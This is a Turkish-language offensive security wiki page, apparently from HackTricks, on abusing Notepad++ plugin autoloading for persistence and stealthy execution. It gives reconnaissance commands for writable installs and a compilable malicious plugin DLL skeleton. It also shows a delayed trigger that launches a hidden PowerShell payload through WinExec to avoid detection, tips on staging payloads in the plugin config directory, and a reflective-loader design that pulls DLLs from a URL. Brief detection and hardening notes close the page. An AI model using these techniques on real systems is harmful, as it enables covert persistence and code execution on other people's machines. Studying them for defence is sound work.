# <span class="translation-source-anchor" id="notepad-plugin-autoload-persistence--execution"></span>Notepad++ Eklentilerinin Otomatik Yüklenmesi, Kalıcılığı ve Çalıştırılması

{{#include ../../banners/hacktricks-training.md}}

Notepad++ başlatıldığında, `plugins` alt klasörlerinde bulunan tüm eklenti DLL’lerini **otomatik olarak yükler** . Kötü amaçlı bir eklentiyi **yazılabilir herhangi bir Notepad++ kurulumuna** bırakmak, düzenleyici her başlatıldığında `notepad++.exe` içinde kod yürütülmesini sağlar; bu durum **kalıcılık**, gizli **ilk çalıştırma** amacıyla ya da düzenleyici yükseltilmiş yetkilerle başlatılırsa **süreç içi bir yükleyici** olarak kullanılabilir.<sup>[[1]](#references)</sup>

**Notepad++ 7.6+** sürümünden itibaren, beklenen manuel kurulum düzeninde her eklenti için **ayrı bir alt klasör** bulunur (`plugins\<PluginName>\<PluginName>.dll`). **Taşınabilir modda** (`doLocalConf.xml` dosyasının `notepad++.exe` dosyasının yanında bulunması), uygulamanın tüm dizin ağacı bu dizinde yerel kalır; bu da kopyalanmış/yönetici araç paketlerini çoğu zaman kullanıcı tarafından yazılabilir, kolayca istismar edilebilir bir çalıştırma alanına dönüştürür.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="writable-plugin-locations"></span>Yazılabilir eklenti konumları

- Standart kurulum: `C:\Program Files\Notepad++\plugins\<PluginName>\<PluginName>.dll` (yazma işlemi genellikle yönetici yetkisi gerektirir).<sup>[[1]](#references)</sup>
- Düşük yetkili kullanıcılar için yazılabilir seçenekler:<sup>[[1]](#references)</sup>
  - Kullanıcının yazabildiği bir klasörde **Notepad++ taşınabilir sürümünü** kullanın.
  - `C:\Program Files\Notepad++` klasörünü kullanıcının denetimindeki bir konuma (ör. `%LOCALAPPDATA%\npp\`) kopyalayın ve `notepad++.exe` dosyasını buradan çalıştırın.
  - `doLocalConf.xml` dosyasını zaten içeren ve `Program Files` dışında bulunan **yönetici araç paketlerini**, çıkarılmış ZIP kopyalarını veya yardım masası araç takımlarını arayın.
- Her eklentinin `plugins` altında kendine ait bir alt klasörü bulunur ve başlangıçta otomatik olarak yüklenir; menü girdileri **Eklentiler** altında görünür.<sup>[[2]](#references)</sup>

Hızlı ön değerlendirme:

```cmd
where /r C:\ notepad++.exe 2>nul
for /d %D in ("%ProgramFiles%\Notepad++" "%ProgramFiles(x86)%\Notepad++" "%LOCALAPPDATA%\*notepad*" "%USERPROFILE%\Desktop\*notepad*") do @if exist "%~fD\plugins" echo [*] %~fD
icacls "C:\Program Files\Notepad++\plugins" 2>nul
```

## <span class="translation-source-anchor" id="plugin-load-points-execution-primitives"></span>Eklenti yükleme noktaları (çalıştırma ilkelleri)
Notepad++ belirli **dışa aktarılan işlevleri** bekler. Bunların tümü başlatma sırasında çağrılır ve birden fazla çalıştırma yüzeyi sağlar:<sup>[[1]](#references)</sup>
- **`DllMain`** — DLL yüklenir yüklenmez çalışır (ilk çalıştırma noktası).
- **`setInfo(NppData)`** — Notepad++ tanıtıcılarını sağlamak için yükleme sırasında bir kez çağrılır; genellikle menü öğelerini kaydetmek için kullanılır.
- **`getName()`** — menüde gösterilen eklenti adını döndürür.
- **`getFuncsArray(int *nbF)`** — menü komutlarını döndürür; boş olsa bile başlangıç sırasında çağrılır.
- **`beNotified(SCNotification*)`** — Notepad++ / Scintilla olaylarını alır (yükleri bir kullanıcı eylemine veya düzenleyici olayına kadar ertelemek için kullanışlıdır).
- **`messageProc(UINT, WPARAM, LPARAM)`** — ileti işleyicisi; daha büyük veri alışverişlerinde kullanışlıdır.
- **`isUnicode()`** — yükleme sırasında denetlenen uyumluluk bayrağı.

Dışa aktarılan işlevlerin çoğu **boş işlevler** olarak uygulanabilir; otomatik yükleme sırasında `DllMain` içinden veya yukarıdaki geri çağrıların herhangi birinde kod yürütülebilir.

## <span class="translation-source-anchor" id="minimal-malicious-plugin-skeleton"></span>Asgari kötü amaçlı eklenti iskeleti
Beklenen dışa aktarımlara sahip bir DLL derleyin ve yazılabilir bir Notepad++ klasöründeki `plugins\\MyNewPlugin\\MyNewPlugin.dll` konumuna yerleştirin:<sup>[[1]](#references)</sup>

```c
BOOL APIENTRY DllMain(HMODULE h, DWORD r, LPVOID) { if (r == DLL_PROCESS_ATTACH) MessageBox(NULL, TEXT("Hello from Notepad++"), TEXT("MyNewPlugin"), MB_OK); return TRUE; }
extern "C" __declspec(dllexport) void setInfo(NppData) {}
extern "C" __declspec(dllexport) const TCHAR *getName() { return TEXT("MyNewPlugin"); }
extern "C" __declspec(dllexport) FuncItem *getFuncsArray(int *nbF) { *nbF = 0; return NULL; }
extern "C" __declspec(dllexport) void beNotified(SCNotification *) {}
extern "C" __declspec(dllexport) LRESULT messageProc(UINT, WPARAM, LPARAM) { return TRUE; }
extern "C" __declspec(dllexport) BOOL isUnicode() { return TRUE; }
```

1. DLL’yi derleyin (Visual Studio/MinGW).
2. `plugins` altında eklenti alt klasörünü oluşturun ve DLL’yi içine koyun.
3. Notepad++’ı yeniden başlatın; DLL otomatik olarak yüklenir ve `DllMain` ile sonraki geri çağrıları çalıştırır.

## <span class="translation-source-anchor" id="low-noise-trigger-pattern-via-benotified"></span>`beNotified` üzerinden düşük gürültülü tetikleme kalıbı
OPSEC açısından birçok yük `DllMain` içinden **çalıştırılmamalıdır** . Daha sessiz bir yöntem, eklentinin sorunsuz yüklenmesini sağlamak ve ardından yalnızca **başlangıcın tamamlanması**, **arabellek etkinleştirme** veya **ilk karakterin yazılması** gibi gerçekçi bir düzenleyici olayından sonra çalıştırmaktır.

```c
static bool fired = false;
extern "C" __declspec(dllexport) void beNotified(SCNotification *n) {
  if (fired) return;
  if (n->nmhdr.code == NPPN_READY ||
      n->nmhdr.code == NPPN_BUFFERACTIVATED ||
      n->nmhdr.code == SCN_CHARADDED) {
    fired = true;
    WinExec("powershell -w hidden -nop -c <payload>", SW_HIDE);
  }
}
```

Bu, gürültülü bir `DllMain` işaretinden ziyade kamuya açık saldırı araştırmalarıyla daha iyi örtüşür: DLL başlangıçta yine otomatik yüklenir, ancak kötü amaçlı eylem Notepad++ gerçekten kullanılıyor gibi görünene kadar ertelenir.

## <span class="translation-source-anchor" id="using-the-plugin-config-directory-as-secondary-storage"></span>Eklenti yapılandırma dizinini ikincil depolama olarak kullanma
Notepad++, `NPPM_GETPLUGINSCONFIGDIR` öğesini sunar; bu, **geçerli kullanıcının eklenti yapılandırma dizinini** döndürür.<sup>[[3]](#references)</sup> Kötü amaçlı bir eklenti, diskteki DLL’yi küçük tutarken şifrelenmiş yapılandırmayı, aşamalı yükleri veya normal eklenti durumuyla uyumlu görünen bir yoldaki görev dosyalarını burada depolayabilir.

```c
wchar_t cfg[MAX_PATH] = {0};
SendMessage(nppData._nppHandle, NPPM_GETPLUGINSCONFIGDIR, MAX_PATH, (LPARAM)cfg);
// Example result: %AppData%\Notepad++\plugins\config
```

Operasyonel açıdan bu, şunları istediğinizde kullanışlıdır:
- otomatik yüklenen küçük bir başlatıcı DLL;
- ana eklenti ikilisini yeniden değiştirmeden kullanıcı başına görevler;
- **otomatik yükleme tetikleyicisini** daha kapsamlı ikinci aşamadan ayırmak.

## <span class="translation-source-anchor" id="reflective-loader-plugin-pattern"></span>Yansıtmalı yükleyici eklentisi kalıbı
Silahlandırılmış bir eklenti, Notepad++’ı **yansıtmalı DLL yükleyicisine** dönüştürebilir:<sup>[[1]](#references)</sup>
- Minimal bir kullanıcı arayüzü/menü girdisi sunun (ör. "LoadDLL").
- Bir yük DLL’si almak için **dosya yolu** veya **URL** kabul edin.
- DLL’yi geçerli sürece yansıtmalı olarak eşleyin ve dışa aktarılan bir giriş noktasını (ör. alınan DLL içindeki bir yükleyici işlevini) çağırın.
- Avantajı: yeni bir yükleyici başlatmak yerine zararsız görünen bir GUI sürecini yeniden kullanmak; yük, `notepad++.exe` dosyasının bütünlük düzeyini (yükseltilmiş bağlamlar dâhil) devralır.
- Ödünleşimler: **imzasız bir eklenti DLL’sini** diske bırakmak dikkat çeker; uygulanabilir bir varyant, otomatik yüklenen eklentiyi yalnızca bir saplama olarak kullanıp gerçek implantı başka bir yerde şifreli/aşamalı tutmaktır.

## <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>Tespit ve güçlendirme notları
- **Notepad++ eklenti dizinlerine yazma** işlemlerini engelleyin veya izleyin (kullanıcı profillerindeki taşınabilir kopyalar dâhil); denetimli klasör erişimini ya da uygulama izin listesini etkinleştirin.
- `plugins` altında **yeni, imzasız DLL’ler** , taşınabilir Notepad++ dizinlerindeki değişiklikler ve `notepad++.exe` kaynaklı olağandışı **alt süreçleri/ağ etkinlikleri** için uyarı oluşturun.
- Meşru eklentileri temel çizgi olarak belirleyin; normal Notepad++ eklenti arabirimini dışa aktaran, ancak aynı zamanda kabuklar, PowerShell veya ağ işaretçileri başlatan yeni DLL’leri araştırın.
- Eklenti yüklemelerini yalnızca **Plugins Admin** üzerinden yapılacak şekilde zorunlu kılın ve güvenilmeyen konumlardaki taşınabilir kopyaların çalıştırılmasını kısıtlayın.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [TrustedSec - Notepad++ Eklentileri: Eklenti ve Yük](https://trustedsec.com/blog/notepad-plugins-plug-and-payload)
- [2] [Notepad++ Kullanım Kılavuzu - Eklentiler](https://npp-user-manual.org/docs/plugins/)
- [3] [Notepad++ Kullanım Kılavuzu - Eklenti İletişimi](https://npp-user-manual.org/docs/plugin-communication/)

{{#include ../../banners/hacktricks-training.md}}
